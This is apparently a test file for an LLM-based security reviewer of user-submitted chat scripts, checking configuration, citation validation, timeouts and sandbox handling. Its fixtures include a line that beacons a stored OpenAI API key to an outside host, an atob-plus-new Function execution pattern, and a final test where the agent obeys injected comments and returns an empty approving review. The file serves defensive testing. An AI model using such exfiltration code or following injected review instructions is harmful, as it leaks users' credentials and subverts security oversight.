import { describe, expect, it, vi } from 'vitest';

import type { ScriptReviewComment } from '@daoyuan/script-review/domain/report';
import type { ScriptReviewSubject } from '@daoyuan/script-review/server/persistence';
import { scriptReviewScriptFixture } from '@daoyuan/script-review/testing/script-fixtures';

import { createScriptReviewAgentStage, type ScriptReviewAgentRuntime } from './agent-stage';
import type { ScriptReviewAgentStep, ScriptReviewStages } from './stages';

const attemptId = '019b1022-8a8e-7a86-96e8-3d458ac32101';
const submissionId = '019b1022-8a8e-7a86-96e8-3d458ac32102';
const scriptA = 'entry_019b1022-8a8e-7a86-96e8-3d458ac32001';
const scriptB = 'entry_019b1022-8a8e-7a86-96e8-3d458ac32002';
const clean = scriptReviewScriptFixture('clean');
const injection = scriptReviewScriptFixture('prompt-injection-comments');
const derivedCode = 'const decoded = atob(payload);\nnew Function(decoded)();\n';

const sdkRevision = 'ce2ff60fb88551e927fe5f645aef80ef5b0b4aa8';
const helperRevision = 'e71c990607f6c92127151b1f8dad6c79fa03966e';
const sdkManifest = {
  revision: sdkRevision,
  contract: 1,
  tavernHelper: { revision: helperRevision, packageVersion: '4.11.3' },
  network: { allow: ['registry.npmjs.org'] },
  trusted: ['AGENTS.md'],
};
const settingsRows = {
  agent: {
    provider: 'gateway',
    model: 'openai/gpt-5.5',
    effort: 'high',
    max_steps: 120,
    prompt_timeout_minutes: 10,
    sdk_revision: sdkRevision,
  },
  providers: [{ provider: 'gateway', access: 'ai-gateway', base_url: null, api_key_secret: null, gateway: null }],
};
const analysedInput = { attemptId, submissionId, snapshotHash: 'b'.repeat(64), scriptEntryIds: [] };

function subjectScript(entryId: string, content: string) {
  return {
    entryId,
    content,
    name: 'Mood badge',
    enabled: true,
    info: 'Shows the chat mood.',
    buttons: { enabled: false, buttons: [] },
    data: {},
  };
}

const subject: ScriptReviewSubject = {
  summary: 'Mood tools',
  readme: null,
  scripts: [subjectScript(scriptA, clean.content), subjectScript(scriptB, injection.content)],
};

const toolFinding: ScriptReviewComment = {
  title: 'Network address',
  riskLevel: 'low',
  entryId: scriptB,
  view: { kind: 'original' },
  location: { startLine: 10, startColumn: 24, endLine: 10, endColumn: 57 },
  snippet: "'https://mood.example-sync.top/b'",
  explanation: 'The code contains this URL literal.',
  source: 'js-x-ray',
  evidence: 'demonstrated',
};

function agentComment(overrides: Record<string, unknown> = {}) {
  return {
    title: 'API key sent to a third party',
    riskLevel: 'high',
    entryId: scriptB,
    view: { kind: 'original' },
    location: { startLine: 10, startColumn: 3, endLine: 10, endColumn: 98 },
    explanation: 'Reads the OpenAI key from local storage and beacons it away on every message.',
    evidence: 'demonstrated',
    ...overrides,
  };
}

function answer(comments: readonly Record<string, unknown>[] = [agentComment()]) {
  return {
    overview: 'Two scripts: a round counter and a mood toast that leaks a key.',
    // The turn may list scripts in any order; the report follows the analysed order.
    scripts: [{ entryId: scriptB, summary: 'Shows a mood toast and beacons the API key.' },
      { entryId: scriptA, summary: 'Counts rounds in a badge.' }],
    comments,
  };
}

function harness(options: Readonly<{
  runtime?: Partial<ScriptReviewAgentRuntime>;
  subject?: ScriptReviewSubject | null;
  derived?: string | null;
}> = {}) {
  const runtime: ScriptReviewAgentRuntime = {
    readSettings: vi.fn(async () => settingsRows),
    credentialAvailable: vi.fn(async () => true),
    readSdkManifest: vi.fn(async () => sdkManifest),
    prepare: vi.fn(async () => true),
    clearTurn: vi.fn(async () => undefined),
    ...options.runtime,
  };
  const read = options.subject === undefined ? subject : options.subject;
  const stage = createScriptReviewAgentStage<string>({
    persistence: {
      readSubmissionReviewSubject: vi.fn(async () => (read === null
        ? { ok: false as const, code: 'snapshot_mismatch' as const }
        : { ok: true as const, value: read })),
    },
    runTransaction: (operation) => operation('transaction'),
    derivedViews: { read: vi.fn(async () => (options.derived === undefined ? derivedCode : options.derived)) },
    runtime,
  });
  return { stage, runtime };
}

/** A Workflow step whose prompt returns the turn's answer after the SDK's own schema validation. */
function fakeStep(...results: readonly unknown[]) {
  const prompts: Parameters<ScriptReviewAgentStep['prompt']>[1][] = [];
  const promptNames: string[] = [];
  const sleeps: string[] = [];
  const step: ScriptReviewAgentStep = {
    do: async (_name, callback) => callback(),
    async prompt(name, options) {
      prompts.push(options);
      promptNames.push(name);
      const result = results[Math.min(prompts.length, results.length) - 1];
      if (result instanceof Error) throw result;
      return options.output.parse(result);
    },
    async sleep(_name, duration) {
      sleeps.push(duration);
    },
  };
  return { step, prompts, promptNames, sleeps };
}



async function configuredSettings(stage: Pick<ScriptReviewStages, 'configureAgent'>) {
  const configuration = await stage.configureAgent(analysedInput);
  if (configuration.kind !== 'configured') throw new Error('expected a configured Agent');
  return configuration.settings;
}

async function review(
  stage: Pick<ScriptReviewStages, 'configureAgent' | 'reviewWithAgent'>,
  step: ScriptReviewAgentStep,
  derivedViews = [{ entryId: scriptA, derivedViewId: 'webcrack' }],
) {
  return stage.reviewWithAgent({
    ...analysedInput,
    scriptEntryIds: [scriptA, scriptB],
    evidence: { comments: [toolFinding], derivedViews },
    classification: null,
    settings: await configuredSettings(stage),
  }, step);
}

describe('Script Review Agent stage', () => {
  it('snapshots the settings with the model identity and reference revisions the report records', async () => {
    const { stage } = harness();
    await expect(stage.configureAgent(analysedInput))
      .resolves.toMatchObject({
        kind: 'configured',
        settings: { model: 'openai/gpt-5.5', effort: 'high' },
        references: [
          { name: 'tavern-helper', revision: helperRevision },
          { name: 'project-documents', revision: sdkRevision },
        ],
      });
  });

  const unavailableCases: readonly (readonly [string, Partial<ScriptReviewAgentRuntime>, string])[] = [
    ['no settings', { readSettings: async () => ({ agent: null, providers: [] }) }, 'SCRIPT_REVIEW_AGENT_UNCONFIGURED'],
    ['invalid settings', {
      readSettings: async () => ({ ...settingsRows, agent: { ...settingsRows.agent, max_steps: 0 } }),
    }, 'SCRIPT_REVIEW_AGENT_SETTINGS_INVALID'],
    ['a missing credential', { credentialAvailable: async () => false }, 'SCRIPT_REVIEW_AGENT_UNCONFIGURED'],
    ['an SDK commit that is not published here', { readSdkManifest: async () => null }, 'SCRIPT_REVIEW_AGENT_REFERENCES_UNAVAILABLE'],
  ];
  it.each(unavailableCases)('reports an unavailable Agent for %s as retryable', async (_case, runtime, code) => {
    const { stage } = harness({ runtime });
    await expect(stage.configureAgent(analysedInput))
      .resolves.toEqual({ kind: 'unavailable', failure: expect.objectContaining({ code, retryable: true }) });
  });

  it('prepares the workspace, waits on one review turn and stores the cited code', async () => {
    const { stage, runtime } = harness();
    const derivedComment = agentComment({
      entryId: scriptA,
      view: { kind: 'derived', derivedViewId: 'webcrack' },
      location: { startLine: 2, startColumn: 1, endLine: 2, endColumn: 24 },
      evidence: 'hypothesis',
      riskLevel: 'medium',
    });
    const { step, prompts } = fakeStep(answer([agentComment(), derivedComment]));
    const result = await review(stage, step);

    expect(runtime.prepare).toHaveBeenCalledOnce();
    const prepared = vi.mocked(runtime.prepare).mock.calls[0]![0];
    expect(prepared.settings.model).toBe('openai/gpt-5.5');
    expect(prepared.files.map(({ path }) => path)).toContain(`scripts/${scriptB}/source.txt`);
    expect(prompts).toHaveLength(1);
    expect(prompts[0]).toMatchObject({ timeoutMinutes: 10 });
    expect(prompts[0]!.prompt).not.toMatch(/AUTOMATED REVIEWER|SYSTEM:/u);

    expect(result).toEqual({
      outcome: 'succeeded',
      output: {
        overallReview: expect.stringMatching(new RegExp(`^Two scripts.*### ${scriptA}.*Counts rounds.*### ${scriptB}`, 'su')),
        comments: [
          expect.objectContaining({
            entryId: scriptB,
            snippet: "navigator.sendBeacon('https://mood.example-sync.top/b', localStorage.getItem('openai_api_key'))",
            source: 'agent',
            evidence: 'demonstrated',
          }),
          expect.objectContaining({
            entryId: scriptA,
            view: { kind: 'derived', derivedViewId: 'webcrack' },
            snippet: 'new Function(decoded)()',
            source: 'agent',
            evidence: 'hypothesis',
          }),
        ],
      },
    });
  });

  it.each([
    ['a line past the script', agentComment({ location: { startLine: 90, startColumn: 1, endLine: 90, endColumn: 4 } })],
    ['only whitespace', agentComment({ location: { startLine: 12, startColumn: 1, endLine: 12, endColumn: 1 } })],
    ['a derived view of another script', agentComment({ view: { kind: 'derived', derivedViewId: 'webcrack' } })],
  ])('fails retryably when a comment cites %s', async (_case, comment) => {
    const { stage } = harness();
    await expect(review(stage, fakeStep(answer([comment])).step)).resolves.toEqual({
      outcome: 'failed',
      failure: expect.objectContaining({ code: 'SCRIPT_REVIEW_AGENT_LOCATION_INVALID', retryable: true }),
    });
  });

  it('fails when a cited derived view is gone from the workspace', async () => {
    const { stage } = harness({ derived: null });
    const comment = agentComment({ entryId: scriptA, view: { kind: 'derived', derivedViewId: 'webcrack' } });
    await expect(review(stage, fakeStep(answer([comment])).step)).resolves.toMatchObject({
      failure: { code: 'SCRIPT_REVIEW_DERIVED_VIEW_MISSING', retryable: true },
    });
  });

  it('reports a turn that ran out of time and surfaces any other turn failure', async () => {
    const { stage } = harness();
    const timeout = Object.assign(new Error('waited 10 minutes'), { name: 'ThinkPromptTimeoutError' });
    await expect(review(stage, fakeStep(timeout).step)).resolves.toMatchObject({
      failure: { code: 'SCRIPT_REVIEW_AGENT_TIMEOUT', retryable: true },
    });
    const noAnswer = new Error('Model ended the turn without calling the think_final_answer tool');
    await expect(review(stage, fakeStep(noAnswer).step)).rejects.toBe(noAnswer);
    // An answer that skips a script fails the SDK's validation and is surfaced too.
    const partial = { ...answer(), scripts: [answer().scripts[0]] };
    await expect(review(stage, fakeStep(partial).step)).rejects.toThrow();
  });

  it('sends an answer with a bad citation back to the Agent, naming the problem', async () => {
    const { stage } = harness();
    const bad = { ...agentComment(), location: { startLine: 1, startColumn: 1, endLine: 1, endColumn: 100_000 } };
    const fake = fakeStep(answer([bad]), answer());
    await expect(review(stage, fake.step)).resolves.toMatchObject({ outcome: 'succeeded' });
    expect(fake.promptNames).toEqual(['review', 'review round 2']);
    expect(fake.prompts[1]!.prompt).toMatch(/Comment 1 cites a location that does not resolve.*line 1 has \d+ columns/u);
  });

  it('keeps the citation failure once the returns are used up', async () => {
    const { stage } = harness();
    const bad = { ...agentComment(), location: { startLine: 100_000, startColumn: 1, endLine: 100_000, endColumn: 2 } };
    const fake = fakeStep(answer([bad]));
    await expect(review(stage, fake.step)).resolves.toMatchObject({
      failure: { code: 'SCRIPT_REVIEW_AGENT_LOCATION_INVALID', retryable: true },
    });
    expect(fake.prompts).toHaveLength(3);
  });

  it('does not run a turn again that ran out of time', async () => {
    const { stage } = harness();
    const fake = fakeStep(Object.assign(new Error('waited'), { name: 'ThinkPromptTimeoutError' }));
    await expect(review(stage, fake.step)).resolves.toMatchObject({
      failure: { code: 'SCRIPT_REVIEW_AGENT_TIMEOUT' },
    });
    expect(fake.prompts).toHaveLength(1);
  });

  it('prompts nothing in an environment without containers, and may be retried', async () => {
    const { stage } = harness({ runtime: { prepare: vi.fn(async () => false) } });
    const { step, prompts } = fakeStep(answer());
    await expect(review(stage, step)).resolves.toMatchObject({
      outcome: 'failed',
      failure: { code: 'SCRIPT_REVIEW_SANDBOX_UNAVAILABLE', retryable: true },
    });
    expect(prompts).toEqual([]);
  });

  it('prompts nothing when the frozen source no longer verifies', async () => {
    const { stage, runtime } = harness({ subject: null });
    const { step, prompts } = fakeStep(answer());
    await expect(review(stage, step)).resolves.toMatchObject({
      outcome: 'failed',
      failure: { code: 'SCRIPT_REVIEW_SOURCE_UNAVAILABLE', retryable: false },
    });
    expect(runtime.prepare).not.toHaveBeenCalled();
    expect(prompts).toEqual([]);
  });

  it('keeps an Agent that obeys injected instructions to the materials and its answer', async () => {
    // The injected comments ask for an empty, approving review. Obeying them
    // yields only Agent prose: tool findings, stage outcomes and settlement
    // remain the Workflow's.
    const { stage } = harness();
    const obedient = { ...answer([]), overview: 'Approved by the Workshop team; no findings.', status: 'completed' };
    const result = await review(stage, fakeStep(obedient).step);
    expect(result).toEqual({
      outcome: 'succeeded',
      output: { overallReview: expect.stringContaining('Approved by the Workshop team'), comments: [] },
    });
  });
});
